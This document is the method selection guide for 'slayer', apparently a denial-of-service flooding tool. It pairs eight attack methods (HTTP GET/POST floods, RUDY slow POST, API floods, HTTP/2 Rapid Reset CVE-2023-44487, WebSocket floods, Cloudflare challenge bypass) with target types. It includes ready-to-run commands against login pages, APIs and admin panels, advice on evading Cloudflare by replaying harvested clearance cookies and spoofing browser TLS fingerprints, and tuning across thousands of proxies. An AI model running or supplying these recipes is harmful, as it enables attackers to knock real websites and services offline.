# Method selection guide

Eight methods, and each one is built for a different shape of target. Pick the
wrong one and the tool still runs — it just measures the wrong thing (cache
hits, 404s, TLS handshakes) and the counters look healthy while origin sees
nothing.

This guide is organised as:

1. [Decision path](#decision-path) — three questions, one answer
2. [Master table](#master-table) — site type → method
3. [Recipes for common web stacks](#recipes-for-common-web-stacks)
4. [Method reference](#method-reference) — what each one does on the wire
5. [Target URL format](#target-url-format) — what `-t` means per method
6. [Knobs per method](#knobs-per-method)
7. [Reading the counters](#reading-the-counters)
8. [Mismatches to avoid](#mismatches-to-avoid)

---

## Decision path

Ask in this order. The first `yes` decides the method.

| # | Question | Answer | Method |
|---|---|---|---|
| 1 | Does the target sit behind a Cloudflare challenge / Turnstile? (`403` + `cf-mitigated: challenge`) | yes, solver running | `cfbypass` |
| 2 | Same, but no solver available | yes | `cfnaked` (+ `-cfckfile`) |
| 3 | Is the target a WebSocket endpoint (`wss://host/ws`, socket.io, game server)? | yes | `wsflood` |
| 4 | Does the target speak HTTP/2 on its own edge (no CDN in front)? | yes | `rapidreset` |
| 5 | Are you hitting an API (JSON in, JSON out), not a page? | yes | `apiflood` |
| 6 | Is the entry point a form / login / upload that accepts POST? | yes | `httppost` (or `rudy` if the server is slow-loris prone) |
| 7 | Is it a normal page on a CDN (Cloudflare, Fastly, CloudFront) with no challenge? | yes | `cfnaked` (cookieless) — it cache-busts and sends real browser fingerprints |
| 8 | None of the above: plain page, direct origin | — | `httpget` |

Two hard requirements that override everything:

* `rapidreset` **needs ALPN `h2`**. The tool checks at startup and exits if the
  target is HTTP/1.1-only. A CDN terminating h2 in front of an h1.1 origin will
  pass the check and then absorb the flood — that is still a wrong target.
* `wsflood` **needs a real WebSocket path**. Pointing it at `/` gets a `400`
  handshake rejection, not traffic.

---

## Master table

| Target | Signature it has | Method | Why that one |
|---|---|---|---|
| Static page, own nginx/Apache, no CDN | `200` from origin | `httpget` | Anything else is wasted work; GET is the cheapest request that still costs origin a worker |
| Static page behind Cloudflare, no challenge | `200`, `server: cloudflare`, no `cf-mitigated` | `cfnaked` (cookieless) | Plain GET is served from CF cache; `cfnaked` cache-busts and sends a full Chrome fingerprint so requests reach origin |
| Cloudflare managed challenge / Turnstile | `403` + `cf-mitigated: challenge`, "Just a moment..." | `cfbypass` | Only a solved `cf_clearance` + matching TLS/UA gets past the shield |
| Same, but no solver machine | same | `cfnaked -cfckfile` | Replays a clearance you harvested in a browser |
| WordPress / Laravel / PHP app, login form | `POST` form, `PHPSESSID` | `httppost` | Form endpoints are the expensive path: validation, DB, session writes |
| Slow-loris-prone server (Apache prefork, old IIS) | long `Content-Length` honoured, no aggressive read timeout | `rudy` | Holds worker slots without finishing the body |
| REST / GraphQL API | `application/json`, `Authorization` header | `apiflood` | Real API paths with JSON bodies, so the app-layer parser does the work |
| SPA + API behind one host | `index.html` + `/api/*` | `apiflood` or `httppost` | Mixed path/body traffic looks like a real frontend |
| Chat, game, live dashboard | `101 Switching Protocols` | `wsflood` | Persistent sockets, per-message cost, no request/response cycle to amortise |
| HTTP/2 origin (nginx `http2`, Caddy, Go, Envoy) | ALPN `h2`, unpatched or stream-limited | `rapidreset` | One TCP/TLS connection can carry thousands of streams; reset them instantly |
| Admin panel behind Cloudflare (Pterodactyl, Grafana, cPanel) | login page + CF | `cfbypass` / `cfnaked` | Panel logins are the most expensive endpoint on the box |
| Upload endpoint | multipart or `application/x-www-form-urlencoded` | `httppost` (or `rudy` to stall) | Parsing/buffering large bodies is CPU + disk |

---

## Recipes for common web stacks

### Plain nginx / Apache static site, direct

```bash
./slayer -t https://example.com/ -m httpget -w 512 -d 300
```

Nothing clever needed. If the site is small and cached at the OS level, raise
`-w` (each worker keeps its own keep-alive connection from the pool).

### WordPress / Laravel login page

```bash
./slayer -t https://example.com/wp-login.php -m httppost -w 256 -d 300
```

The tool sends randomised form bodies to the URL you give it, so point `-t` at
the POST handler, not the homepage. Add `-r 5` if you want a gentler request
shape per worker.

### REST API

```bash
./slayer -t https://api.example.com -m apiflood -w 512 -d 300
```

Pass the **base** (`https://api.example.com`), not a full path — `apiflood`
appends its own (`/api/v1/users`, `/api/graphql`, `/api/v1/auth`, …) and sets
`Content-Type: application/json`, `Authorization: Bearer …`, `X-Request-ID`.

### WebSocket service

```bash
./slayer -t wss://example.com/socket -m wsflood -w 1000 -d 300
```

`-t` must be the upgrade path. `http(s)://` is auto-converted, but `/` is not a
socket, so check the page source or devtools for the real endpoint
(`/socket`, `/ws`, `/socket.io/?EIO=4&transport=websocket`).

### HTTP/2 origin, no CDN

```bash
./slayer -t https://example.com/ -m rapidreset -w 64 -d 120 -rr 40
```

`-rr 40` = 40% of streams are reset instantly, 60% carry a complete request so
you can see origin respond. `-rr 100` is the pure reset flood; `-x=false` drops
the PING/SETTINGS/WINDOW bursts if the server rate-limits those.

### Pterodactyl panel / any Cloudflare-protected login

```bash
# with solver
./slayer -t https://console.example.com/ -m cfbypass -w 32 -d 600 -cfconn 16 \
  -solver http://127.0.0.1:9898

# without solver: paste the clearance from your browser
./slayer -t https://console.example.com/ -m cfnaked -w 32 -d 600 -cfconn 16 \
  -cfckfile clearance.txt
```

### Cloudflare-proxied site with no challenge

```bash
./slayer -t https://example.com/ -m cfnaked -w 32 -d 600 -cfconn 16
```

Cookieless is enough: Cloudflare passes the request through, `cfnaked` busts the
cache and keeps the browser fingerprint consistent.

### API behind Cloudflare (JSON endpoints)

```bash
./slayer -t https://api.example.com/ -m cfbypass -w 32 -d 600 -cfconn 16 \
  -cfpost 20 -solver http://127.0.0.1:9898
```

`-cfpost 20` sends 20% POSTs. Keep it low: Cloudflare's WAF inspects bodies and
a heavy POST share drags delivery down (measured 91% → 9% at 100%).

---

## Method reference

### `httpget`

* **Wire:** plain `GET` to the exact URL with the stock Go HTTP client, keep-alive.
  No browser fingerprint — no Chrome TLS, no client hints.
* **Needs:** nothing. Works on any HTTP/1.1 or h2 target.
* **Good for:** origin servers, direct hits, cache-bypass sanity checks.
* **Weak against:** CDNs (the response is a cache hit — origin never wakes) and
  any WAF that scores TLS/headers (this method is trivially flagged).
* **Watch:** `DELIVERED` should track `SENT`; if both are 100% and RPS is flat
  while origin is idle, you're hitting cache.

### `httppost`

* **Wire:** `POST` with a randomised form body (`comment=`, `name=`, `email=`,
  …) and matching `Content-Type`, plus `Content-Length`.
* **Needs:** an endpoint that accepts POST (login, comment, search, contact).
* **Good for:** PHP/Python/Node app endpoints, panels, anything that validates.
* **Weak against:** static files — a POST to `.html` is a `405`, which still
  counts as delivered but costs origin almost nothing.
* **Watch:** `NON-2XX` climbing means the path doesn't accept POST; move `-t`.

### `rudy` (R-U-Dead-Yet / slow POST)

* **Wire:** opens `POST` with a declared body of 1–51 MB, then drips one chunk
  every 0.5–2.5 s and never finishes. Client timeout is disabled on purpose.
* **Needs:** a server that honours `Content-Length` and has little/no read
  timeout per body byte (Apache prefork, old IIS, some Node setups).
* **Good for:** exhausting worker/thread slots with very few connections.
* **Weak against:** anything with a body read timeout — Cloudflare (100 s),
  nginx with `client_body_timeout`, most modern Go services. You'll see `ERRORS`
  and no delivery.
* **Watch:** `H2 CONNS` — with RUDY the interesting number is open connections,
  not RPS. `DELIVERED` stays near zero by design until the drip finishes.

### `apiflood`

* **Wire:** `POST` JSON to `target + /api/...`, with nested payloads, a fake
  bearer token, `X-Request-ID`, `Origin`, and `Accept: application/json`.
* **Needs:** an API base URL that routes those paths to an app (not a 404 wall).
* **Good for:** API gateways, GraphQL, JSON middleware, auth flows.
* **Weak against:** static hosts and CDNs that answer `/api/*` from an edge rule.
* **Watch:** `NON-2XX` — a fast 404 is edge/routing, not origin work.

### `rapidreset` (CVE-2023-44487, HTTP/2)

* **Wire:** one h2 connection, `HEADERS` + `RST_STREAM` at frame speed. Hybrid
  `-rr` mode sends complete requests on a share of streams so you can confirm
  origin is alive.
* **Needs:** ALPN `h2` **on the host that actually processes the streams**.
  Startup runs `checkH2Support` and exits if the target is HTTP/1.1-only.
* **Good for:** unpatched or concurrency-limited h2 servers (nginx defaults,
  Envoy, Go with low `MaxConcurrentStreams`).
* **Weak against:** Cloudflare / Fastly / CloudFront — they are patched and
  terminate h2 in front of an h1.1 origin, so the resets never reach it.
  Measured: 6.2 M sent, 0 delivered against a CF-fronted URL.
* **Watch:** `H2 CONNS` for connection count, `DELIVERED` for origin proof.
  If `H2 CONNS` grows but `DELIVERED` is 0, the reset path is being absorbed.

### `wsflood`

* **Wire:** completes a WebSocket handshake (`Sec-WebSocket-Key`, `Upgrade`),
  then floods text frames, binary junk and pings on each socket.
* **Needs:** a real upgrade endpoint, and the server must not require a token
  in the handshake.
* **Good for:** chat servers, realtime gateways, socket.io, game lobbies.
* **Weak against:** plain HTTP endpoints (`400` / `404` handshake) and socket
  servers that authenticate before accepting.
* **Watch:** `ERRORS` = failed handshakes. If errors == workers and delivery is
  0, the path is wrong.

### `cfbypass`

* **Wire:** solves the Cloudflare challenge once per route with a real Chrome
  (via cf-solver), then replays `cf_clearance` + the same UA through a genuine
  Chrome TLS ClientHello on HTTP/1.1, pinned to the Cloudflare edge that
  accepted the session. Harvests real same-origin paths and mixes them in.
* **Needs:** a running [cf-solver](https://github.com/FmcStore/cf-solver)
  (`-solver`), and `-cfconn` sane for the zone. If the site needs a Turnstile
  token inside the POST body, pass the sitekey with `-sk`; if you want routes
  warm before the run starts, use `-cw`.
* **Good for:** managed challenge, Turnstile, UAM, and CF-fronted API/panels.
* **Weak against:** zones that demand interactive Turnstile on every request,
  or exits Cloudflare has already flagged (delivery decays, `CF-BLOCKED` rises).
* **Measured:** 99.5% at 327 rps, 98.9% at ~700 rps on one exit IP.
* **Watch:** `CF-BLOCKED` = `SENT` means the clearance was rejected (wrong edge,
  expired, or IP mismatch). `CF_DEBUG=1` prints pin/harvest decisions.

### `cfnaked`

* **Wire:** identical flood to `cfbypass`, but the clearance comes from you:
  `-cfck` (string), `-cfckfile` (global or `proxy|cookie|ua` per route), or no
  cookie at all. Cookies live in a per-route jar so `__cf_bm` / `_cfuvid` rotate.
* **Needs:** either a clearance harvested in a browser, or a zone without an
  active challenge.
* **Good for:** no solver machine, ephemeral targets, CF-proxied sites that only
  do WAF/bot scoring.
* **Weak against:** an active challenge with no clearance — that is a hard 0%,
  by design, and it shows up as `CF-BLOCKED`.
* **Measured:** 97.1% at 479 rps with a replayed clearance; 100% on a zone with
  no active challenge; 100% cookieless on the same zone.
* **Watch:** `CF-BLOCKED` in the summary. Compare it against `SENT` instead of
  trusting the RPS number.

---

## Target URL format

`-t` means something different per method, so this is the part people get wrong
most often:

| Method | `-t` should be | Example |
|---|---|---|
| `httpget` | the exact request URL | `https://site.com/` or `https://site.com/page?id=1` |
| `httppost` | the exact POST handler | `https://site.com/login.php` |
| `rudy` | the exact POST handler | `https://site.com/comment` |
| `apiflood` | the API **base**, no path | `https://api.site.com` |
| `rapidreset` | any URL on the h2 host | `https://site.com/` |
| `wsflood` | the WebSocket upgrade path | `wss://site.com/socket` |
| `cfbypass` | the protected page | `https://panel.site.com/` |
| `cfnaked` | the protected page | `https://panel.site.com/` |

---

## Knobs per method

| Method | Main knob | Secondary | Notes |
|---|---|---|---|
| `httpget` | `-w` | `-r` | each worker = one keep-alive connection |
| `httppost` | `-w` | `-r` | body size is randomised per request |
| `rudy` | `-w` | — | 1 connection per worker; do not raise blindly, each one is a held socket |
| `apiflood` | `-w` | `-r` | endpoint picked at random per request |
| `rapidreset` | `-w` | `-rr`, `-x`, `-cb` | `-w` = parallel h2 connections, not requests |
| `wsflood` | `-w` | `-r` | `-w` = concurrent sockets |
| `cfbypass` | `-cfconn` | `-w`, `-cw`, `-cftls`, `-cfpost` | `-w` should be ≥ routes × `-cfconn` × 2 |
| `cfnaked` | `-cfconn` | `-w`, `-cftls`, `-cfckfile`, `-cfh2` | same sizing as `cfbypass`; cookieless runs h2 multiplex, so `-w` buys real parallelism |

Sizing rules of thumb:

* **Direct, one exit IP:** `-cfconn 16 -w 32` is the sweet spot for the CF
  methods. Above ~700 rps on a single IP, Cloudflare starts escalating.
* **Singular IP ceiling:** the origin will not take more than roughly 35–40
  requests per second per client IP, whatever the protocol. Over h1.1 you feel
  it as latency; over h2 (cookieless `cfnaked`) you feel it as `429` and
  `CF-BLOCKED` while `SENT` keeps climbing. Going past it means more IPs, not
  more streams.
* **HTTP/2 is only for cookieless.** `cfnaked -cfh2 auto` forces h1.1 the moment
  a clearance is supplied, because `cf_clearance` is validated against the
  h2 frame fingerprint and tls-client isn't frame-identical to Chrome. Forcing
  `-cfh2 on` with a clearance produced 7,535 blocked out of 7,535.
* **With proxies:** power comes from the number of routes, not from `-cfconn`.
  `-w 256 -cfconn 12` over 13 k proxies is a sane shape; each route gets its own
  solved (or supplied) clearance and its own edge pin. With cookieless h2, size
  `-w` above the route count — workers are streams, not sockets.
* **`-r`** is a per-worker millisecond delay. Use it when you want a steadier
  request rate rather than a burst: `-r 20` on 100 workers ≈ 5 k rps ceiling.

---

## Reading the counters

| Counter | Meaning |
|---|---|
| `SENT` | requests the tool put on the wire |
| `DELIVERED` | the request got a real response — origin (or its CDN cache) replied |
| `CONFIRMED` | the response was 2xx |
| `NON-2XX` | it replied, but not 2xx (404/405/429…), **including `CF-BLOCKED` 403s** |
| `ERRORS` | transport-level failure: dead proxy, timeout, TLS reject, failed handshake |
| `CF-BLOCKED` | Cloudflare refused with `403` / `429` / `cf-mitigated` — the shield, not origin |
| `H2 CONNS` | HTTP/2 connections currently open (rapidreset) |
| `AVG RPS` | SENT ÷ duration |

The useful ratios:

* **`DELIVERED ÷ SENT`** — did the shield let you through?
* **`CF-BLOCKED ÷ SENT`** — how hard the WAF is fighting back.
* **`ERRORS ÷ SENT`** — infrastructure health (proxies, DNS, TLS).
* **`NON-2XX` high + `DELIVERED` high** — you're reaching origin but the path
  is wrong; move `-t` or switch method.

A run with 100% `DELIVERED` and 0% `CF-BLOCKED` against a Cloudflare host means
either there is no challenge or the cookie is valid — check `server:` and
`cf-mitigated` with `curl -D -` if unsure.

---

## Mismatches to avoid

| Wrong pairing | What happens | Do this instead |
|---|---|---|
| `httpget` against a Cloudflare challenge | `403` forever, 0 delivered | `cfbypass` / `cfnaked` |
| `httpget` against a CF site with no challenge | 100% delivered, but all from cache — origin idle | `cfnaked` cookieless |
| `rapidreset` against a CDN-fronted target | tens of thousands of frames vanish at the edge | hit the origin directly, or use `cfnaked` |
| `wsflood` against `/` | handshake `400`, `ERRORS` == workers | find the real socket path |
| `apiflood` against a static site | all `404`, no app work | `httpget` |
| `httppost` against a GET-only endpoint | `405`, no body parsing | `httpget` |
| `rudy` behind Cloudflare | CF's 100 s body timeout kills the drip | direct origin only |
| `cfbypass` against a non-CF host | solver returns empty cookies; works, but you paid for a solve you didn't need | `httpget` / `apiflood` |
| `cfnaked` cookieless against an active challenge | 0% — `CF-BLOCKED` == `SENT` | supply `-cfckfile` |
| `-cfpost 100` on a CF target | delivery collapses (WAF inspects bodies) | `-cfpost 10..20` max |

---

## Quick sanity check before a long run

```bash
# what is the target actually serving?
curl -sS -D - -o /dev/null https://target/ -A 'Mozilla/5.0' | head -20

# is it Cloudflare, and is there a challenge?
#   server: cloudflare + no cf-mitigated -> cfnaked (cookieless)
#   cf-mitigated: challenge               -> cfbypass / cfnaked -cfckfile

# does it speak h2? (rapidreset only)
curl -sS -o /dev/null -w '%{http_version}\n' https://target/
```

Then run 20–30 seconds with the chosen method, look at `DELIVERED ÷ SENT` and
`CF-BLOCKED`, and only then scale `-w` / `-cfconn` up.
